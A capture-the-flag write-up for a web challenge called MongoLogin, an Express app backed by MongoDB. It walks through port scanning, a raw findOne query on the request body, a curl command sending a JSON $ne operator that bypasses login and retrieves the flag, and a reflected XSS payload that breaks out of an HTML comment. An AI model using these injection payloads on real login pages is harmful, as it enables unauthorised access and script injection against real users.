![cover](images/mongologin/cover.jpg)

## Overview

MongoLogin is a web challenge, an Express app backed by MongoDB. The source ships with the challenge, and login.js does a raw findOne on the request body, which makes the classic NoSQL operator injection the whole challenge.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.x.x
PORT     STATE SERVICE
27590/tcp open  unknown
$ curl -s http://target:27590/ | grep -o "<title>[^<]*"
$ # Express app, /login POST, index renders the flag for authenticated sessions
```

## The vulnerable code

The source ships with the challenge. login.js does a raw findOne on the request body:

```bash
findOne({ username: req.body.username, password: req.body.password })
```

## Foothold: auth bypass

The gotcha is the body parser order. The urlencoded parser with extended:false keeps password[$ne] as a literal key, so the working vector is the JSON body, parsed by express.json which handles nested objects:

```bash
$ curl -s -X POST http://target:27590/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":"x"}}' -i
HTTP/1.1 302 Found
Set-Cookie: connect.sid=...
$ curl -s -b cookie.txt http://target:27590/
nestcon{dbescape_5a8745c3db90}
```

The flag is the FLAG environment variable rendered on the index page for an authenticated session. The port maps per spawn, the compose file maps 15343:3000 and the lab re-maps per instance.

A secondary quirk: the failed login page echoes the username through an unescaped debug variable into an HTML comment, so a username like --><svg onload=alert(document.domain)> breaks out into reflected XSS. The session cookie is HttpOnly, so the impact is same origin actions rather than session theft.
